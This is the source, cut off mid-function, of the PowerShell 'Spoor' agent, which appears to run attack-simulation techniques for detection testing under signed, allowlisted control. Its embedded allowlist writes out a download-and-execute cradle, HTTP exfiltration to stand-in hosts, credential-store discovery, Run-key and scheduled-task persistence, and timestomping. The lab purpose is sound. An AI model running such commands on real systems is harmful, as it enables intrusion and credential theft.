<#
.SYNOPSIS
  Spoor agent: runs Spoor's lab simulation techniques on this machine.

.DESCRIPTION
  Installed by install.ps1 as %ProgramData%\Spoor\agent.ps1 and started by the scheduled task
  "\Spoor Agent". Every 10-20 seconds it asks Spoor (over signed HTTP) whether a step is due,
  runs it, and reports the result.

  Safety:
  - Every response from Spoor must carry a valid HMAC signature bound to the request's nonce,
    or it is ignored.
  - A command runs only if it is exactly a legal fill of the technique's template in the
    allowlist embedded below (generated from Spoor's technique YAML at build time). Anything
    else is refused and reported, never run.
  - The agent never logs its secret. If it can't reach Spoor for expiry_days (default 7), it
    uninstalls itself.

  Known Spoor infrastructure (not campaign activity): this folder, the "\Spoor Agent" task,
  the local account spoor-agent (if chosen), and HTTP to Spoor on /agent/v1/*.
  Remove everything with Uninstall-SpoorAgent.ps1.

  Windows PowerShell 5.1 compatible. Plain PowerShell only: no compiled code.

.PARAMETER Action
  run (default): poll forever. once: poll a single time and print what happened.
.PARAMETER NoMain
  Load the functions without starting (used by install.ps1 and the Pester tests).
#>
[CmdletBinding()]
param(
    [ValidateSet('run', 'once')] [string] $Action = 'run',
    [switch] $NoMain
)
Set-StrictMode -Version 1
$ErrorActionPreference = 'Stop'

$SpoorAgentVersion = '0.1.0'
$SpoorRoot = if ($env:ProgramData) { Join-Path $env:ProgramData 'Spoor' } else { Join-Path ([IO.Path]::GetTempPath()) 'Spoor' }
$SpoorSkewSeconds = 300
$SpoorLogMaxBytes = 256KB
$SpoorLogKeep = 5
$SpoorDpapiEntropy = [Text.Encoding]::UTF8.GetBytes('spoor-agent-v1')

# Loop state (Start-SpoorAgent resets these; defaults keep the functions usable on their own).
$SpoorLastRttMs = $null      # round trip of the last request, reported at check-in
$SpoorCheckinEvery = 600     # seconds; Spoor may change it
$SpoorNextCheckin = 0
$SpoorLastWrite = 0          # last time last-contact.txt was written
$SpoorTaskCount = 0

# Placeholder character classes. Keep in sync with spoor/agent/templates.py.
$SpoorPlaceholderClass = @{
    name = '[A-Za-z0-9]{4,32}'
    hex  = '[0-9a-f]{8}'
}
# What @@sink@@ may be (keep in sync with SINK_URL_PATTERN in spoor/agent/templates.py): a plain
# http(s) URL, so substituting it can never add quotes, spaces or shell metacharacters.
$SpoorSinkUrlPattern = 'https?://(?:[A-Za-z0-9.-]+|\[[0-9A-Fa-f:.]+\])(?::[0-9]{1,5})?(?:/[A-Za-z0-9._~-]+)*/?'

# --- BEGIN GENERATED ALLOWLIST (scripts/gen_agent_allowlist.py; do not edit) ---
$SpoorAllowlistJson = @'
{
 "c2-dns-beacon": {
  "cleanup": null,
  "run": "nslookup @@hex@@.c2-@@name@@.invalid",
  "shell": "cmd"
 },
 "c2-http-beacon": {
  "cleanup": null,
  "run": "Invoke-WebRequest -Uri '@@sink@@/beacon/@@hex@@' -UserAgent 'Mozilla/4.0 (compatible; MSIE 7.0; Windows NT 6.0)' -UseBasicParsing | Out-Null",
  "shell": "powershell"
 },
 "coll-clipboard": {
  "cleanup": null,
  "run": "Get-Clipboard",
  "shell": "powershell"
 },
 "coll-stage-archive": {
  "cleanup": "Remove-Item -Path (Join-Path $env:TEMP '@@name@@') -Recurse -Force -ErrorAction SilentlyContinue; Remove-Item -Path (Join-Path $env:TEMP '@@name@@.zip') -Force -ErrorAction SilentlyContinue",
  "run": "$ProgressPreference = 'SilentlyContinue'; $d = Join-Path $env:TEMP '@@name@@'; New-Item -ItemType Directory -Path $d -Force | Out-Null; 1..5 | ForEach-Object { Set-Content -Path (Join-Path $d ('doc' + $_ + '.txt')) -Value ([guid]::NewGuid().ToString()) }; Compress-Archive -Path (Join-Path $d '*') -DestinationPath (Join-Path $env:TEMP '@@name@@.zip') -Force",
  "shell": "powershell"
 },
 "cred-browser-path": {
  "cleanup": null,
  "run": "Get-ChildItem -Path (Join-Path $env:LOCALAPPDATA 'Google\\Chrome\\User Data') -Filter 'Login Data*' -Recurse -ErrorAction SilentlyContinue | Select-Object -ExpandProperty FullName",
  "shell": "powershell"
 },
 "cred-cmdkey": {
  "cleanup": null,
  "run": "cmdkey /list",
  "shell": "cmd"
 },
 "cred-file-grep": {
  "cleanup": null,
  "run": "findstr /s /i /m password \"%USERPROFILE%\\Documents\\*.txt\"",
  "shell": "cmd"
 },
 "cred-vaultcmd": {
  "cleanup": null,
  "run": "vaultcmd /list",
  "shell": "cmd"
 },
 "disc-av-query": {
  "cleanup": null,
  "run": "Get-CimInstance -Namespace root/SecurityCenter2 -ClassName AntiVirusProduct | Select-Object -Property displayName,productState",
  "shell": "powershell"
 },
 "disc-ipconfig": {
  "cleanup": null,
  "run": "ipconfig /all",
  "shell": "cmd"
 },
 "disc-local-admins": {
  "cleanup": null,
  "run": "net localgroup administrators",
  "shell": "cmd"
 },
 "disc-net-user": {
  "cleanup": null,
  "run": "net user",
  "shell": "cmd"
 },
 "disc-net-view": {
  "cleanup": null,
  "run": "net view",
  "shell": "cmd"
 },
 "disc-netstat": {
  "cleanup": null,
  "run": "netstat -ano",
  "shell": "cmd"
 },
 "disc-nltest": {
  "cleanup": null,
  "run": "nltest /domain_trusts",
  "shell": "cmd"
 },
 "disc-systeminfo": {
  "cleanup": null,
  "run": "systeminfo",
  "shell": "cmd"
 },
 "disc-tasklist": {
  "cleanup": null,
  "run": "tasklist /svc",
  "shell": "cmd"
 },
 "disc-whoami-all": {
  "cleanup": null,
  "run": "whoami /all",
  "shell": "cmd"
 },
 "evas-defender-prefs": {
  "cleanup": null,
  "run": "Get-MpPreference | Select-Object -Property DisableRealtimeMonitoring,ExclusionPath,ExclusionExtension,ExclusionProcess",
  "shell": "powershell"
 },
 "evas-eventlog-query": {
  "cleanup": null,
  "run": "wevtutil gli Security",
  "shell": "cmd"
 },
 "evas-hidden-file": {
  "cleanup": "attrib -h \"%TEMP%\\@@name@@.dat\" & del /f /q \"%TEMP%\\@@name@@.dat\"",
  "run": "echo @@hex@@ > \"%TEMP%\\@@name@@.dat\" & attrib +h \"%TEMP%\\@@name@@.dat\"",
  "shell": "cmd"
 },
 "evas-timestomp": {
  "cleanup": "Remove-Item -Path (Join-Path $env:TEMP '@@name@@.log') -Force -ErrorAction SilentlyContinue",
  "run": "$p = Join-Path $env:TEMP '@@name@@.log'; Set-Content -Path $p -Value '@@hex@@'; $old = (Get-Date).AddYears(-2); (Get-Item $p).CreationTime = $old; (Get-Item $p).LastWriteTime = $old",
  "shell": "powershell"
 },
 "exec-cim-process": {
  "cleanup": null,
  "run": "Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine='cmd /c whoami > NUL'}",
  "shell": "powershell"
 },
 "exec-cmd-chain": {
  "cleanup": null,
  "run": "echo @@hex@@ & whoami & hostname & ver",
  "shell": "cmd"
 },
 "exec-ps-cradle": {
  "cleanup": null,
  "run": "powershell.exe -NoP -W Hidden -C \"IEX (New-Object Net.WebClient).DownloadString('@@sink@@/stage/@@hex@@.ps1')\"",
  "shell": "cmd"
 },
 "exec-ps-cradle-invalid": {
  "cleanup": null,
  "run": "powershell.exe -NoP -W Hidden -C \"IEX (New-Object Net.WebClient).DownloadString('http://stage-@@name@@.invalid/@@hex@@.ps1')\"",
  "shell": "cmd"
 },
 "exec-ps-encoded": {
  "cleanup": null,
  "run": "whoami; hostname; Write-Output 'spoor-@@hex@@'",
  "shell": "powershell_encoded"
 },
 "exfil-http-post": {
  "cleanup": null,
  "run": "$f = Join-Path $env:TEMP '@@name@@.bin'; try { $b = New-Object byte[] 4096; (New-Object Random).NextBytes($b); [IO.File]::WriteAllBytes($f, $b); Invoke-WebRequest -Uri '@@sink@@/up/@@hex@@' -Method Post -InFile $f -ContentType 'application/octet-stream' -UseBasicParsing | Out-Null } finally { Remove-Item -Path $f -Force -ErrorAction SilentlyContinue }",
  "shell": "powershell"
 },
 "exfil-http-post-invalid": {
  "cleanup": null,
  "run": "$f = Join-Path $env:TEMP '@@name@@.bin'; try { $b = New-Object byte[] 4096; (New-Object Random).NextBytes($b); [IO.File]::WriteAllBytes($f, $b); Invoke-WebRequest -Uri 'http://exfil-@@name@@.invalid/up/@@hex@@' -Method Post -InFile $f -ContentType 'application/octet-stream' -UseBasicParsing -TimeoutSec 15 | Out-Null } catch { } finally { Remove-Item -Path $f -Force -ErrorAction SilentlyContinue }",
  "shell": "powershell"
 },
 "lat-admin-share": {
  "cleanup": null,
  "run": "dir \\\\localhost\\C$",
  "shell": "cmd"
 },
 "lat-winrm-probe": {
  "cleanup": null,
  "run": "Test-NetConnection -ComputerName 127.0.0.1 -Port 5985 -InformationLevel Quiet",
  "shell": "powershell"
 },
 "noise-benign-web": {
  "cleanup": null,
  "run": "Invoke-WebRequest -Uri '@@sink@@/benign' -UseBasicParsing | Out-Null",
  "shell": "powershell"
 },
 "noise-ipconfig": {
  "cleanup": null,
  "run": "ipconfig",
  "shell": "cmd"
 },
 "noise-list-docs": {
  "cleanup": null,
  "run": "Get-ChildItem -Path ([Environment]::GetFolderPath('MyDocuments')) -ErrorAction SilentlyContinue | Select-Object -First 10 -Property Name",
  "shell": "powershell"
 },
 "noise-notepad": {
  "cleanup": null,
  "run": "$p = Start-Process -FilePath notepad.exe -PassThru; Start-Sleep -Seconds 2; Stop-Process -Id $p.Id -Force",
  "shell": "powershell"
 },
 "noise-nslookup": {
  "cleanup": null,
  "run": "nslookup microsoft.com",
  "shell": "cmd"
 },
 "noise-ping": {
  "cleanup": null,
  "run": "ping -n 2 127.0.0.1",
  "shell": "cmd"
 },
 "noise-process-top": {
  "cleanup": null,
  "run": "Get-Process | Sort-Object -Property CPU -Descending | Select-Object -First 5 -Property Name,Id,CPU",
  "shell": "powershell"
 },
 "noise-schtasks-query": {
  "cleanup": null,
  "run": "schtasks /query /fo LIST",
  "shell": "cmd"
 },
 "noise-services": {
  "cleanup": null,
  "run": "Get-Service | Where-Object Status -eq 'Running' | Select-Object -First 10 -Property Name",
  "shell": "powershell"
 },
 "noise-system-events": {
  "cleanup": null,
  "run": "Get-WinEvent -LogName System -MaxEvents 5 | Select-Object -Property TimeCreated,Id",
  "shell": "powershell"
 },
 "noise-tasklist": {
  "cleanup": null,
  "run": "tasklist",
  "shell": "cmd"
 },
 "pers-runkey": {
  "cleanup": "reg delete HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v @@name@@ /f",
  "run": "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v @@name@@ /t REG_SZ /d \"cmd.exe /c echo spoor-@@hex@@\" /f",
  "shell": "cmd"
 },
 "pers-schtask": {
  "cleanup": "schtasks /delete /tn \"@@name@@\" /f",
  "run": "schtasks /create /tn \"@@name@@\" /tr \"cmd.exe /c echo spoor\" /sc onlogon /f",
  "shell": "cmd"
 },
 "pers-startup-folder": {
  "cleanup": "Remove-Item -Path (Join-Path ([Environment]::GetFolderPath('Startup')) '@@name@@.bat') -Force -ErrorAction SilentlyContinue",
  "run": "$f = Join-Path ([Environment]::GetFolderPath('Startup')) '@@name@@.bat'; Set-Content -Path $f -Value '@echo spoor-@@hex@@'",
  "shell": "powershell"
 }
}
'@
# --- END GENERATED ALLOWLIST ---

# ---------------------------------------------------------------------- crypto helpers
function ConvertTo-SpoorHex([byte[]] $Bytes) {
    $sb = New-Object Text.StringBuilder ($Bytes.Length * 2)
    foreach ($b in $Bytes) { [void]$sb.Append($b.ToString('x2')) }
    $sb.ToString()
}

function Get-SpoorSha256Hex([byte[]] $Bytes) {
    if ($null -eq $Bytes) { $Bytes = [byte[]]@() }
    $sha = [Security.Cryptography.SHA256]::Create()
    try { ConvertTo-SpoorHex $sha.ComputeHash($Bytes) } finally { $sha.Dispose() }
}

function Get-SpoorHmacHex([byte[]] $Key, [string] $Text) {
    $h = New-Object Security.Cryptography.HMACSHA256 (, $Key)
    try { ConvertTo-SpoorHex $h.ComputeHash([Text.Encoding]::UTF8.GetBytes($Text)) } finally { $h.Dispose() }
}

function Test-SpoorEqual([string] $A, [string] $B) {
    # Constant-time comparison for MACs: never -eq, which stops at the first difference.
    if ($null -eq $A -or $null -eq $B) { return $false }
    $x = [Text.Encoding]::ASCII.GetBytes($A)
    $y = [Text.Encoding]::ASCII.GetBytes($B)
    $diff = $x.Length -bxor $y.Length
    $n = [Math]::Max($x.Length, $y.Length)
    for ($i = 0; $i -lt $n; $i++) {
        $p = if ($i -lt $x.Length) { $x[$i] } else { 0 }
        $q = if ($i -lt $y.Length) { $y[$i] } else { 0 }
        $diff = $diff -bor ($p -bxor $q)
    }
    $diff -eq 0
}

function New-SpoorNonce {
    $bytes = New-Object byte[] 16
    $rng = [Security.Cryptography.RandomNumberGenerator]::Create()
    try { $rng.GetBytes($bytes) } finally { $rng.Dispose() }
    ConvertTo-SpoorHex $bytes
}

function Get-SpoorNow { [double][DateTimeOffset]::UtcNow.ToUnixTimeSeconds() }

function Get-SpoorRequestMac([byte[]] $Key, [string] $Timestamp, [string] $Nonce, [string] $Method,
                             [string] $PathWithQuery, [byte[]] $Body) {
    $text = @('spoor-req-v1', $Timestamp, $Nonce, $Method.ToUpperInvariant(), $PathWithQuery,
              (Get-SpoorSha256Hex $Body)) -join "`n"
    Get-SpoorHmacHex $Key $text
}

function Get-SpoorResponseMac([byte[]] $Key, [string] $Timestamp, [string] $RequestNonce,
                              [int] $StatusCode, [byte[]] $Body) {
    $text = @('spoor-resp-v1', $Timestamp, $RequestNonce, [string]$StatusCode,
              (Get-SpoorSha256Hex $Body)) -join "`n"
    Get-SpoorHmacHex $Key $text
}

function Test-SpoorResponse([byte[]] $Key, [string] $RequestNonce, [int] $StatusCode, [byte[]] $Body,
                            [string] $Timestamp, [string] $Signature, [double] $Now) {
    # Returns $null when the response is authentic and fresh, else the reason it isn't.
    if (-not $Signature -or -not $Timestamp) { return 'unsigned response' }
    if ($Timestamp -notmatch '^[0-9]{1,12}$') { return 'malformed response timestamp' }
    if ([Math]::Abs($Now - [double]$Timestamp) -gt $SpoorSkewSeconds) { return 'response timestamp outside the 5-minute window' }
    $expected = Get-SpoorResponseMac $Key $Timestamp $RequestNonce $StatusCode $Body
    if (-not (Test-SpoorEqual $expected $Signature)) { return 'bad response signature' }
    $null
}

# ---------------------------------------------------------------------- allowlist (rule 1)
function ConvertTo-SpoorAllowlist([string] $Json) {
    # A case-sensitive dictionary: technique ids must match exactly.
    $dict = New-Object 'System.Collections.Generic.Dictionary[string,object]' ([StringComparer]::Ordinal)
    $parsed = $Json | ConvertFrom-Json
    foreach ($p in $parsed.PSObject.Properties) { $dict[$p.Name] = $p.Value }
    , $dict
}

function Get-SpoorTemplatePattern([string] $Template, [string] $SinkUrl) {
    $parts = [regex]::Split($Template, '@@([a-z]+)@@')   # literal, name, literal, ...
    $sb = New-Object Text.StringBuilder
    [void]$sb.Append('\A')
    for ($i = 0; $i -lt $parts.Count; $i++) {
        $part = $parts[$i]
        if ($i % 2 -eq 0) { [void]$sb.Append([regex]::Escape($part)) }
        elseif ($part -ceq 'sink') { [void]$sb.Append([regex]::Escape($SinkUrl.TrimEnd('/'))) }
        elseif ($part -ceq 'name' -or $part -ceq 'hex') { [void]$sb.Append($SpoorPlaceholderClass[$part]) }
        else { throw "unknown placeholder @@$part@@" }
    }
    [void]$sb.Append('\z')
    $sb.ToString()
}

function Test-SpoorSinkUrl([string] $SinkUrl) {
    [regex]::IsMatch($SinkUrl, '\A' + $SpoorSinkUrlPattern + '\z')
}

function Test-SpoorCommand($Allowlist, [string] $TechniqueId, [string] $Phase, [string] $Shell,
                           [string] $Command, [string] $SinkUrl) {
    # Returns $null if $Command is exactly a legal fill of the technique's template, else why not.
    if ($TechniqueId -cnotmatch '^[a-z0-9]+(-[a-z0-9]+)*$' -or -not $Allowlist.ContainsKey($TechniqueId)) {
        return "unknown technique '$TechniqueId'"
    }
    if ($Phase -cne 'run' -and $Phase -cne 'cleanup') { return "unknown phase '$Phase'" }
    $entry = $Allowlist[$TechniqueId]
    $template = $entry.$Phase
    if (-not $template) { return "$TechniqueId has no $Phase command" }
    if ($Shell -cne $entry.shell) { return "shell '$Shell' does not match the technique ($($entry.shell))" }
    if ($null -eq $Command) { return 'command is not text' }
    if (-not (Test-SpoorSinkUrl $SinkUrl)) { return 'the enrolled sink URL is not a plain http(s) URL' }
    $pattern = Get-SpoorTemplatePattern $template $SinkUrl
    if (-not [regex]::IsMatch($Command, $pattern)) { return "command does not match the technique's template" }
    $null
}

# ---------------------------------------------------------------------- running a step
function Get-SpoorLaunch([string] $Shell, [string] $Command) {
    # Keep in sync with spoor/agent/launch.py (the answer key shows these command lines).
    if ($Shell -ceq 'powershell_encoded') {
        $b64 = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($Command))
        return @{ File = 'powershell.exe'; Arguments = "-NoProfile -EncodedCommand $b64" }
    }
    if ($Shell -ceq 'powershell') {
        return @{ File = 'powershell.exe'; Arguments = "-NoProfile -NonInteractive -Command `"$Command`"" }
    }
    if ($Shell -ceq 'cmd') { return @{ File = 'cmd.exe'; Arguments = "/c $Command" } }
    throw "unknown shell '$Shell'"
}

function Invoke-SpoorProcess([hashtable] $Launch, [int] $TimeoutSeconds) {
    $psi = New-Object Diagnostics.ProcessStartInfo
    $psi.FileName = $Launch.File
    $psi.Arguments = $Launch.Arguments
    $psi.UseShellExecute = $false
    $psi.CreateNoWindow = $true
    $psi.RedirectStandardOutput = $true
    $psi.RedirectStandardError = $true
    $proc = New-Object Diagnostics.Process
    $proc.StartInfo = $psi
    [void]$proc.Start()
    $out = $proc.StandardOutput.ReadToEndAsync()
    $err = $proc.StandardError.ReadToEndAsync()
    if (-not $proc.WaitForExit($TimeoutSeconds * 1000)) {
        try { & taskkill.exe /PID $proc.Id /T /F 2>&1 | Out-Null } catch { try { $proc.Kill() } catch { } }
        return @{ outcome = 'timeout'; error = "timed out after $TimeoutSeconds s on the target" }
    }
    $proc.WaitForExit()  # let the output readers finish
    $text = $out.Result + $err.Result
    if ($text.Length -gt 2048) { $text = $text.Substring(0, 2048) + "`n...[truncated]" }
    @{ outcome = 'ran'; exit_code = $proc.ExitCode; output = $text }
}

# ---------------------------------------------------------------------- HTTP
function Invoke-SpoorHttp([string] $Url, [byte[]] $Body, [hashtable] $Headers, [int] $TimeoutMs = 30000) {
    $req = [Net.HttpWebRequest]::Create($Url)
    $req.Method = 'POST'
    $req.Timeout = $TimeoutMs
    $req.ReadWriteTimeout = $TimeoutMs
    $req.ContentType = 'application/json'
    $req.UserAgent = "SpoorAgent/$SpoorAgentVersion"
    $req.Proxy = $null      # lab traffic goes straight to Spoor, never through a proxy
    $req.KeepAlive = $false
    foreach ($k in $Headers.Keys) { $req.Headers[$k] = $Headers[$k] }
    $req.ContentLength = $Body.Length
    if ($Body.Length -gt 0) {
        $stream = $req.GetRequestStream()
        try { $stream.Write($Body, 0, $Body.Length) } finally { $stream.Close() }
    }
    try {
        $resp = $req.GetResponse()
    } catch {
        $e = $_.Exception
        while ($e -and -not ($e -is [Net.WebException])) { $e = $e.InnerException }
        if ($e -and $e.Response) { $resp = $e.Response } else { throw }
    }
    try {
        # Read at most 1 MB: Spoor's replies are small, and an unsigned flood is ignored anyway.
        $ms = New-Object IO.MemoryStream
        $in = $resp.GetResponseStream()
        $buf = New-Object byte[] 65536
        while (($n = $in.Read($buf, 0, $buf.Length)) -gt 0) {
            if ($ms.Length + $n -gt 1MB) { throw 'response from Spoor is too large' }
            $ms.Write($buf, 0, $n)
        }
        @{
            Status    = [int]$resp.StatusCode
            Body      = $ms.ToArray()
            Timestamp = $resp.Headers['X-Spoor-Timestamp']
            Signature = $resp.Headers['X-Spoor-Sig']
        }
    } finally { $resp.Close() }
}

function ConvertTo-SpoorBody($Payload) {
    [Text.Encoding]::UTF8.GetBytes(($Payload | ConvertTo-Json -Compress -Depth 5))
}

function Invoke-SpoorSigned([string] $PathWithQuery, $Payload) {
    # POST a signed request and return the verified, parsed response (throws if it isn't authentic).
    $body = ConvertTo-SpoorBody $Payload
    $ts = [string][int64](Get-SpoorNow)
    $nonce = New-SpoorNonce
    $sig = Get-SpoorRequestMac $script:SpoorKey $ts $nonce 'POST' $PathWithQuery $body
    $clock = [Diagnostics.Stopwatch]::StartNew()
    $r = Invoke-SpoorHttp ($script:SpoorConfig.url + $PathWithQuery) $body @{
        'X-Spoor-Agent' = $script:SpoorConfig.agent_id; 'X-Spoor-Timestamp' = $ts
        'X-Spoor-Nonce' = $nonce; 'X-Spoor-Sig' = $sig
    }
    $script:SpoorLastRttMs = [int]$clock.ElapsedMilliseconds   # reported at the next check-in
    $problem = Test-SpoorResponse $script:SpoorKey $nonce $r.Status $r.Body $r.Timestamp $r.Signature (Get-SpoorNow)
    if ($problem) { throw "ignored a response from Spoor: $problem (HTTP $($r.Status))" }
    @{ Status = $r.Status; Data = ([Text.Encoding]::UTF8.GetString($r.Body) | ConvertFrom-Json) }
}

# ---------------------------------------------------------------------- logging + state
function Write-SpoorLog([string] $Message) {
    # Small rotating log. Never pass secrets, tokens or command output here.
    try {
        $dir = Join-Path $SpoorRoot 'logs'
        if (-not (Test-Path $dir)) { New-Item -ItemType Directory -Path $dir -Force | Out-Null }
        $log = Join-Path $dir 'agent.log'
        if ((Test-Path $log) -and (Get-Item $log).Length -gt $SpoorLogMaxBytes) {
            for ($i = $SpoorLogKeep - 1; $i -ge 1; $i--) {
                $older = Join-Path $dir "agent.$i.log"
                if (Test-Path $older) { Move-Item $older (Join-Path $dir "agent.$($i + 1).log") -Force }
            }
            Move-Item $log (Join-Path $dir 'agent.1.log') -Force
        }
        $line = '{0} {1}' -f [DateTime]::UtcNow.ToString('yyyy-MM-ddTHH:mm:ssZ'), $Message
        Add-Content -Path $log -Value $line -Encoding UTF8
    } catch { }
}

function Read-SpoorConfig {
    $path = Join-Path $SpoorRoot 'agent.json'
    $config = Get-Content -Raw -Path $path | ConvertFrom-Json
    Add-Type -AssemblyName System.Security
    $protected = [Convert]::FromBase64String($config.secret_dpapi)
    $script:SpoorKey = [Security.Cryptography.ProtectedData]::Unprotect(
        $protected, $SpoorDpapiEntropy, [Security.Cryptography.DataProtectionScope]::LocalMachine)
    $script:SpoorConfig = $config
}

function Get-SpoorLastContact {
    $path = Join-Path $SpoorRoot 'last-contact.txt'
    if (Test-Path $path) { return [double](Get-Content -Raw $path) }
    Get-SpoorNow
}

function Set-SpoorLastContact([double] $Now) {
    # Written at most every 5 minutes; survives restarts so expiry counts real time away.
    if ($Now - $script:SpoorLastWrite -lt 300) { return }
    Set-Content -Path (Join-Path $SpoorRoot 'last-contact.txt') -Value ([string][int64]$Now) -Encoding ASCII
    $script:SpoorLastWrite = $Now
}

# ---------------------------------------------------------------------- uninstall
# (Set-SpoorLogonDeny is also in Uninstall-SpoorAgent.ps1; a test keeps the copies identical.)
function Set-SpoorLogonDeny([string] $Sid, [bool] $Present) {
    # Adds or removes *SID on the deny-interactive and deny-RDP logon rights (via secedit).
    $work = Join-Path $env:TEMP ('spoor-secedit-' + [guid]::NewGuid().ToString('N'))
    New-Item -ItemType Directory -Path $work -Force | Out-Null
    try {
        $export = Join-Path $work 'export.inf'
        & secedit.exe /export /cfg $export /areas USER_RIGHTS /quiet | Out-Null
        $current = if (Test-Path $export) { Get-Content -Path $export -Encoding Unicode } else { @() }
        $lines = @('[Unicode]', 'Unicode=yes', '[Version]', 'signature="$CHICAGO$"', 'Revision=1', '[Privilege Rights]')
        foreach ($right in @('SeDenyInteractiveLogonRight', 'SeDenyRemoteInteractiveLogonRight')) {
            $existing = $current | Where-Object { $_ -match "^\s*$right\s*=" } | Select-Object -First 1
            $values = @()
            if ($existing) { $values = @(($existing -split '=', 2)[1].Split(',') | ForEach-Object { $_.Trim() } | Where-Object { $_ }) }
            $values = @($values | Where-Object { $_ -ne "*$Sid" })
            if ($Present) { $values += "*$Sid" }
            $lines += "$right = " + ($values -join ',')
        }
        $cfg = Join-Path $work 'spoor.inf'
        Set-Content -Path $cfg -Value $lines -Encoding Unicode
        & secedit.exe /configure /db (Join-Path $work 'spoor.sdb') /cfg $cfg /areas USER_RIGHTS /quiet | Out-Null
    } finally {
        Remove-Item -Path $work -Recurse -Force -ErrorAction SilentlyContinue
    }
}

function Invoke-SpoorSelfUninstall([string] $Why) {
    # The uninstall must outlive this process (it deletes our task, files and, for the
    # spoor-agent account, the user we run as), so it runs from a one-shot SYSTEM task.
    Write-SpoorLog "uninstalling: $Why"
    $src = Join-Path $SpoorRoot 'Uninstall-SpoorAgent.ps1'
    $copy = Join-Path $env:SystemRoot 'Temp\Uninstall-SpoorAgent.ps1'
    Copy-Item $src $copy -Force
    $taskAction = New-ScheduledTaskAction -Execute 'powershell.exe' -Argument (
        "-NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -File `"$copy`" -Quiet")
    $principal = New-ScheduledTaskPrincipal -UserId 'SYSTEM' -LogonType ServiceAccount -RunLevel Highest
    Register-ScheduledTask -TaskName 'Spoor Agent Uninstall' -TaskPath '\' -Action $taskAction `
        -Principal $principal -Description 'Removes the Spoor agent (known Spoor infrastructure).' -Force | Out-Null
    Start-ScheduledTask -TaskName 'Spoor Agent Uninstall' -TaskPath '\'
}

# ---------------------------------------------------------------------- the loop
function Invoke-SpoorTask($Task) {
    $script:SpoorTaskCount++
    $reason = Test-SpoorCommand $script:SpoorAllowlist $Task.technique_id $Task.phase $Task.shell `
        $Task.command $script:SpoorConfig.sink_url
    if ($reason) {
        Write-SpoorLog "REFUSED step $($Task.step_id) ($($Task.technique_id)): $reason"
        $result = @{ outcome = 'refused'; error = $reason }
    } else {
        $timeout = [Math]::Min([Math]::Max([int]$Task.timeout, 5), 600)
        try {
            $result = Invoke-SpoorProcess (Get-SpoorLaunch $Task.shell $Task.command) $timeout
        } catch {
            $result = @{ outcome = 'error'; error = $_.Exception.Message }
        }
        Write-SpoorLog "step $($Task.step_id) ($($Task.technique_id), $($Task.phase)): $($result.outcome) $($result.exit_code)"
    }
    $result.step_id = [int64]$Task.step_id
    $result.account = Get-SpoorAccountName
    for ($try = 1; $try -le 3; $try++) {
        try { [void](Invoke-SpoorSigned '/agent/v1/result' $result); return }
        catch { Write-SpoorLog "result for step $($Task.step_id) not delivered (try $try): $($_.Exception.Message)"; Start-Sleep -Seconds 5 }
    }
}

function Get-SpoorLocalIp([string] $Url) {
    # The address this machine uses to reach Spoor. A UDP "connect" only picks a route; no
    # packet is sent.
    $u = [Uri]$Url
    $udp = New-Object Net.Sockets.UdpClient
    try { $udp.Connect($u.Host, $u.Port); $udp.Client.LocalEndPoint.Address.ToString() }
    finally { $udp.Close() }
}

function Get-SpoorAccountName {
    try { [Security.Principal.WindowsIdentity]::GetCurrent().Name }
    catch { "$env:USERDOMAIN\$env:USERNAME" }   # off Windows (the Pester tests run on Linux too)
}

function Get-SpoorOsName {
    try { $os = Get-CimInstance Win32_OperatingSystem -ErrorAction Stop; "$($os.Caption) $($os.Version)" }
    catch { '' }
}

function Test-SpoorElevated {
    $principal = New-Object Security.Principal.WindowsPrincipal ([Security.Principal.WindowsIdentity]::GetCurrent())
    $principal.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
}

function Get-SpoorPosture {
    # Fixed, read-only probes: the same ones agentless preflight runs over WinRM
    # (POSTURE_SCRIPT in spoor/preflight.py). Not techniques; they never change anything.
    $p = @{ utc = [DateTime]::UtcNow.ToString('o'); ps_version = $PSVersionTable.PSVersion.ToString() }
    try {
        $p.scriptblock = [int](Get-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging' -ErrorAction Stop).EnableScriptBlockLogging
    } catch { $p.scriptblock = 0 }
    try {
        $p.cmdline = [int](Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\Audit' -ErrorAction Stop).ProcessCreationIncludeCmdLine_Enabled
    } catch { $p.cmdline = 0 }
    try {
        $csv = & auditpol.exe /get '/subcategory:{0CCE922B-69AE-11D9-BED3-505054503030}' /r | ConvertFrom-Csv
        $p.audit_process = [string]$csv.'Inclusion Setting'
    } catch { $p.audit_process = '' }
    try { $sysmon = Get-Service -Name 'Sysmon*' -ErrorAction SilentlyContinue | Select-Object -First 1 }
    catch { $sysmon = $null }
    $p.sysmon = if ($sysmon) { [string]$sysmon.Name } else { '' }
    $p.sysmon_status = if ($sysmon) { [string]$sysmon.Status } else { '' }
    try { $p.defender_rtp = [string](Get-MpComputerStatus -ErrorAction Stop).RealTimeProtectionEnabled }
    catch { $p.defender_rtp = '' }
    $p
}

function ConvertTo-SpoorProbeResult($Exception) {
    # How a request to the sink failed, in preflight's words (REVERSE_RESULTS in
    # spoor/preflight.py): refused | timeout | unreachable | dns | http | error.
    $sock = ''; $web = ''; $e = $Exception
    while ($e) {
        if ($e -is [System.Net.Sockets.SocketException] -and -not $sock) { $sock = [string]$e.SocketErrorCode }
        if ($e -is [System.Net.WebException] -and -not $web) { $web = [string]$e.Status }
        $e = $e.InnerException
    }
    if ($sock -eq 'ConnectionRefused') { return 'refused' }
    if ($sock -eq 'TimedOut' -or $web -eq 'Timeout') { return 'timeout' }
    if ($sock -in 'HostUnreachable', 'NetworkUnreachable') { return 'unreachable' }
    if ($sock -in 'HostNotFound', 'NoData', 'TryAgain' -or $web -eq 'NameResolutionFailure') { return 'dns' }
    if ($web -eq 'ProtocolError') { return 'http' }
    if ($Exception -and $Exception.GetType().Name -match 'Timeout|TaskCanceled') { return 'timeout' }
    'error'
}

function Test-SpoorSinkPath {
    # Fetch <sink>/preflight/<token> the way techniques reach the sink: Invoke-WebRequest with
    # this account's proxy settings (the agent's own requests skip the proxy). Spoor counts the
    # sink as reachable only if the sink saw this token, so a proxy answering in its place
    # doesn't count. The result feeds preflight's reverse-path row and the sink fallback.
